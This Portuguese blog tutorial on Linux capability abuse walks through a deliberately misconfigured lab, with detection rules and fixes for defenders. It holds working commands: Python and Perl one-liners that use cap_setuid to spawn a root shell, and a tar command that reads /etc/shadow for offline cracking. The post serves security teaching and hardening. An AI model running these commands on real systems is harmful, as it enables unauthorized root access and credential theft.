---
title: "Abuso de Linux Capabilities — Escalando Privilégios Sem o Bit SUID"
date: 2026-12-24
description: "Como capabilities de arquivo mal atribuídas (cap_setuid, cap_dac_read_search, cap_setgid) permitem elevação de privilégios em Linux, e como detectar e remediar essas configurações em um ambiente de laboratório."
category: privesc
os: [linux]
difficulty: medium
mitre_tactic: TA0004
mitre_technique: T1548
tags: [capabilities, linux, privesc, getcap, setcap, gtfobins, hardening]
status: published
lang: pt
---

<div class="callout callout-danger">
  <div class="callout-title">☠ APENAS PARA USO AUTORIZADO</div>
  <div class="callout-body">
    Todo o conteúdo abaixo foi produzido em uma máquina de laboratório isolada,
    propositalmente mal configurada, usando IPs privados e dados fictícios.
    Execute estas técnicas somente em sistemas que você possui ou para os quais
    tem autorização escrita de teste.
  </div>
</div>

## O que são Linux Capabilities?

Historicamente, o modelo de privilégios do Linux era binário: ou um processo rodava como `root` (UID 0) e podia fazer tudo, ou rodava como usuário comum e quase nada. As *capabilities*, introduzidas no kernel 2.2, quebram os poderes do `root` em unidades menores e independentes — por exemplo, `CAP_NET_BIND_SERVICE` permite abrir portas abaixo de 1024 sem ser root, e `CAP_SYS_TIME` permite ajustar o relógio do sistema.

Em teoria, isso reduz a superfície de ataque: um servidor web pode receber apenas a capability de bind sem jamais ter poder total. Na prática, administradores frequentemente atribuem capabilities perigosas a binários para "resolver" um problema de permissão sem entender as consequências. Uma única capability mal colocada pode ser tão perigosa quanto o bit SUID esquecido que já discutimos em outro post.

> **MITRE ATT&CK:** Mapeia para [T1548 — Abuse Elevation Control Mechanism](https://attack.mitre.org/techniques/T1548/) sob a tática de Escalonamento de Privilégios (TA0004).

---

## Lab Setup

Para reproduzir com segurança, use uma VM Linux descartável (Ubuntu/Debian) em rede NAT ou host-only, sem acesso a produção. A máquina do laboratório usada aqui tem IP privado `10.10.50.20/24` e já contém um shell de usuário sem privilégios (`labuser` — EXEMPLO).

```bash
# Confirme que você é um usuário comum (não root)
id
# uid=1000(labuser) gid=1000(labuser) groups=1000(labuser)
```

Para preparar o cenário vulnerável (como "administrador" do lab, uma única vez):

```bash
# Instala libcap2-bin, que traz getcap/setcap
sudo apt-get install -y libcap2-bin

# Configuração INTENCIONALMENTE insegura para o laboratório
sudo cp /usr/bin/python3 /usr/local/bin/python3-cap
sudo setcap cap_setuid+ep /usr/local/bin/python3-cap
```

<div class="callout callout-warn">
  <div class="callout-title">⚠ ATENÇÃO</div>
  <div class="callout-body">
    Nunca aplique <code>setcap</code> em interpretadores (python, perl, ruby)
    em sistemas reais. É exatamente essa a falha que vamos explorar.
  </div>
</div>

---

## Passo 1 — Enumerando capabilities

O comando-chave é `getcap`. Numa avaliação, varra o sistema de arquivos inteiro buscando binários com capabilities atribuídas:

```bash
# -r recursivo, suprime erros de permissão
getcap -r / 2>/dev/null
```

Saída típica no lab:

```text
/usr/bin/ping = cap_net_raw+ep
/usr/local/bin/python3-cap = cap_setuid+ep
/usr/bin/mtr-packet = cap_net_raw+ep
```

O `ping` com `cap_net_raw` é esperado e benigno. O que salta aos olhos é `python3-cap` com **`cap_setuid+ep`** — um interpretador completo autorizado a mudar o próprio UID. Isso é uma via direta para root.

Entenda a notação: as letras após o `+` são os *flags* da capability.

| Flag | Significado |
|---|---|
| `e` | Effective — a capability está ativa no momento da execução |
| `p` | Permitted — o processo pode ativar a capability |
| `i` | Inheritable — passada a processos filhos sob certas condições |

A combinação `+ep` é a mais imediatamente explorável, pois a capability já está efetiva.

---

## Passo 2 — Capabilities perigosas a procurar

Nem toda capability leva a root. Estas são as que merecem atenção imediata durante um pentest:

| Capability | Impacto | Via de abuso |
|---|---|---|
| `cap_setuid` | Alterar UID do processo | `setuid(0)` → shell root |
| `cap_setgid` | Alterar GID do processo | Acesso a grupos privilegiados |
| `cap_dac_read_search` | Ignorar checagens de leitura | Ler `/etc/shadow`, chaves SSH |
| `cap_dac_override` | Ignorar todas as checagens DAC | Ler/escrever qualquer arquivo |
| `cap_sys_admin` | "Quase root" | Mount, namespaces, muitos vetores |
| `cap_sys_ptrace` | Anexar a processos | Injeção em processos root |

---

## Passo 3 — Explorando cap_setuid

Com um interpretador carregando `cap_setuid`, o ataque é direto: chamar `setuid(0)` para assumir o UID do root e então abrir um shell. Técnicas como esta estão catalogadas publicamente no [GTFOBins](https://gtfobins.github.io/).

```bash
/usr/local/bin/python3-cap -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

Verifique o resultado:

```bash
id
# uid=0(root) gid=1000(labuser) groups=1000(labuser)
```

O `uid=0` confirma a elevação. Observe que o `gid` continua o do usuário — para ambientes que dependem de GID, adicione `os.setgid(0)` antes (requer também `cap_setgid`).

O mesmo princípio vale para outros interpretadores, caso o lab os exponha:

```bash
# Perl com cap_setuid
perl -e 'use POSIX qw(setuid); setuid(0); exec "/bin/bash";'
```

---

## Passo 4 — Explorando cap_dac_read_search

Nem toda capability dá shell direto, mas muitas dão algo quase tão útil: leitura de arquivos sensíveis. Suponha que o lab tenha um binário de cópia com essa capability:

```bash
# Cenário de lab: tar com cap_dac_read_search
getcap /usr/local/bin/tar-cap
# /usr/local/bin/tar-cap = cap_dac_read_search+ep
```

Com ela, é possível empacotar arquivos normalmente ilegíveis — por exemplo, o hash de senhas em `/etc/shadow` — para cracking offline:

```bash
/usr/local/bin/tar-cap cf /tmp/s.tar /etc/shadow
tar xf /tmp/s.tar -C /tmp/
cat /tmp/etc/shadow | head -n 2
```

```text
root:$6$EXEMPLO$abcdefghijklmnop...:19000:0:99999:7:::
labuser:$6$EXEMPLO$0123456789abcd...:19000:0:99999:7:::
```

Os hashes acima são fictícios (sufixo `EXEMPLO`). Num exercício autorizado, eles seguiriam para análise offline com ferramentas públicas de auditoria de senha.

---

## Detecção & Mitigação

### Indicadores para o time azul

| Indicador | Fonte | Regra sugerida |
|---|---|---|
| `setcap` executado | auditd | Watch em `/usr/sbin/setcap` e syscall `capset` |
| Interpretador com UID 0 inesperado | EDR / `ps` | Processo `python`/`perl` com `euid=0` sem pai root legítimo |
| Binário com cap fora de pacote | Integridade | `getcap -r /` comparado a baseline aprovado |
| Leitura de `/etc/shadow` por não-root | auditd | Watch de acesso em `-w /etc/shadow -p r` |

Exemplo de regra auditd:

```bash
# Alerta sempre que capabilities forem definidas
auditctl -a always,exit -F arch=b64 -S capset -k cap_change

# Monitora leitura do arquivo de senhas
auditctl -w /etc/shadow -p r -k shadow_read
```

### Correções para administradores

A regra de ouro: **capabilities nunca devem recair sobre interpretadores ou ferramentas genéricas** (python, perl, tar, ruby, node). Prefira dar a capability a um binário pequeno e dedicado, ou use `systemd` com `AmbientCapabilities` escopadas a um serviço específico.

```bash
# Auditar o que existe hoje
getcap -r / 2>/dev/null

# Remover uma capability perigosa
setcap -r /usr/local/bin/python3-cap

# Alternativa moderna: conceder a capability só ao serviço, via systemd
# [Service]
# AmbientCapabilities=CAP_NET_BIND_SERVICE
# CapabilityBoundingSet=CAP_NET_BIND_SERVICE
```

Inclua a varredura `getcap -r /` no seu pipeline de hardening e compare contra uma baseline. Ferramentas de benchmark (CIS) e scanners de privesc em laboratório também sinalizam essas configurações automaticamente.

---

## Resumo

| Passo | Ação | Comando-chave |
|---|---|---|
| 1 | Enumerar capabilities | `getcap -r / 2>/dev/null` |
| 2 | Identificar caps perigosas | Procurar `cap_setuid`, `cap_dac_*` |
| 3 | Elevar via `cap_setuid` | `python3-cap -c 'os.setuid(0)...'` |
| 4 | Ler arquivos via `cap_dac_read_search` | `tar-cap cf ... /etc/shadow` |
| Defesa | Remover e monitorar | `setcap -r`, auditd em `capset` |

<div class="callout callout-danger">
  <div class="callout-title">☠ Aviso Legal</div>
  <div class="callout-body">
    Este material é exclusivamente educacional e destinado a profissionais de
    segurança atuando em ambientes autorizados. O uso destas técnicas contra
    sistemas sem permissão explícita é crime. A KBM Security não se
    responsabiliza pelo uso indevido do conteúdo. Pratique somente em
    laboratórios próprios.
  </div>
</div>
